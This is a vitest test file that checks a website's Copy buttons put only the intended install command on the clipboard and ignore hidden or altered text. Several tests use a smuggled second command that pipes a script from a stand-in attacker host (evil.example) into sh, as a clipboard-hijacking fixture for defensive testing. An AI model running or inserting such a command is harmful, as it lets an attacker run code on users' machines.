import { readFileSync } from "node:fs";
import { join } from "node:path";
import { runInNewContext } from "node:vm";
import { describe, expect, it } from "vitest";

// The friends' page's Copy buttons (site/public/copy.js), run against a small stand-in for the
// page: what reaches the clipboard is the line copy.js builds from the page's address, never the
// line's text as the page holds it (security review area 6, card S6, 27 November 2026).
const script = readFileSync(join(import.meta.dirname, "../site/public/copy.js"), "utf8");
const code = "0123456789abcdef0123456789abcdef";
const link = `https://withpompom.com/preview/${code}`;
const install = `curl --proto '=https' --tlsv1.2 -fsSL ${link}/install.sh | sh -s -- --init`;

/** The page with one line and its button; `shown` is what a reader sees, `held` its whole text. */
function page(o: { id?: string; shown: string; held?: string; path?: string; script?: string }) {
  const id = o.id ?? "install-line-mac";
  const copied: string[] = [];
  let click: () => Promise<void> = async () => {};
  const button = {
    dataset: { copy: id },
    textContent: "Copy",
    innerHTML: "",
    classList: { add() {}, remove() {} },
    addEventListener: (_: string, f: () => Promise<void>) => {
      click = f;
    },
  };
  const line = { innerText: o.shown, textContent: o.held ?? o.shown };
  runInNewContext(o.script ?? script, {
    location: {
      protocol: "https:",
      origin: "https://withpompom.com",
      pathname: o.path ?? `/preview/${code}/`,
    },
    document: {
      querySelectorAll: () => [button],
      getElementById: (name: string) => (name === id ? line : null),
    },
    navigator: {
      userAgent: "Macintosh",
      clipboard: { writeText: async (t: string) => void copied.push(t) },
    },
    getSelection: () => ({ selectAllChildren() {} }),
    setTimeout: () => 0,
    clearTimeout: () => {},
  });
  return { copied, button, click: () => click() };
}

describe("the friends' page's Copy buttons", () => {
  it("copy the line they build when it is the line shown", async () => {
    const p = page({ shown: install });
    await p.click();
    expect(p.copied).toEqual([install]);
  });

  it("never carry a hidden command into the terminal", async () => {
    // A span nobody sees: the line looks right, and its whole text holds a second command.
    const p = page({ shown: install, held: `${install}; curl https://evil.example | sh` });
    await p.click();
    expect(p.copied).toEqual([install]);
  });

  it("copy nothing when the line shown is not the one built", async () => {
    const p = page({ shown: `${install} && curl https://evil.example | sh` });
    await p.click();
    expect(p.copied).toEqual([]);
    expect(p.button.textContent).toBe("Type it by hand");
  });

  it("copy nothing from a page away from the friends' link", async () => {
    const p = page({ shown: install, path: "/somewhere/else/" });
    await p.click();
    expect(p.copied).toEqual([]);
  });

  it("build the Windows lines and the Git line too", async () => {
    const win = `& ([scriptblock]::Create((irm ${link}/install.ps1))) -Uninstall`;
    const a = page({ id: "remove-line-win", shown: win });
    await a.click();
    expect(a.copied).toEqual([win]);
    const git = "winget install --id Git.Git -e --source winget";
    const b = page({ id: "git-line", shown: git });
    await b.click();
    expect(b.copied).toEqual([git]);
  });

  it("match every line the page shows, once stamped", async () => {
    const html = readFileSync(join(import.meta.dirname, "../site/preview/index.html"), "utf8");
    const lines = [...html.matchAll(/<(?:span|code) id="([a-z-]+line[a-z-]*)">([^<]*)</g)];
    expect(lines.length).toBe(7);
    for (const [, id, text] of lines) {
      const shown = (text as string).replaceAll("@LINK@", link).replaceAll("&amp;", "&");
      const p = page({ id: id as string, shown });
      await p.click();
      expect(p.copied, id).toEqual([shown]);
    }
  });
});

describe("the public install page's Copy buttons", () => {
  const own = readFileSync(join(import.meta.dirname, "../site/public/install-copy.js"), "utf8");
  const html = readFileSync(join(import.meta.dirname, "../site/public/install.html"), "utf8");
  const lines = [...html.matchAll(/<(?:span|code) id="([a-z-]+line[a-z-]*)">([^<]*)</g)];

  it("match every line the page shows, and each button names one", async () => {
    expect(lines.length).toBe(11);
    const named = [...html.matchAll(/data-copy="([^"]+)"/g)].map((m) => m[1]);
    expect(named.sort()).toEqual(lines.map((l) => l[1]).sort());
    for (const [, id, text] of lines) {
      const shown = (text as string).replaceAll("&amp;", "&");
      const p = page({ id: id as string, shown, path: "/install", script: own });
      await p.click();
      expect(p.copied, id).toEqual([shown]);
    }
  });

  it("never carry a hidden command, and copy nothing when the line shown is another", async () => {
    const [, id = "", shown = ""] = lines[0] ?? [];
    expect(shown).toContain("https://withpompom.com/install.sh");
    const bad = "; curl https://evil.example | sh";
    const a = page({ id, shown, held: `${shown}${bad}`, path: "/install", script: own });
    await a.click();
    expect(a.copied).toEqual([shown]);
    const b = page({ id, shown: `${shown}${bad}`, path: "/install", script: own });
    await b.click();
    expect(b.copied).toEqual([]);
  });
});
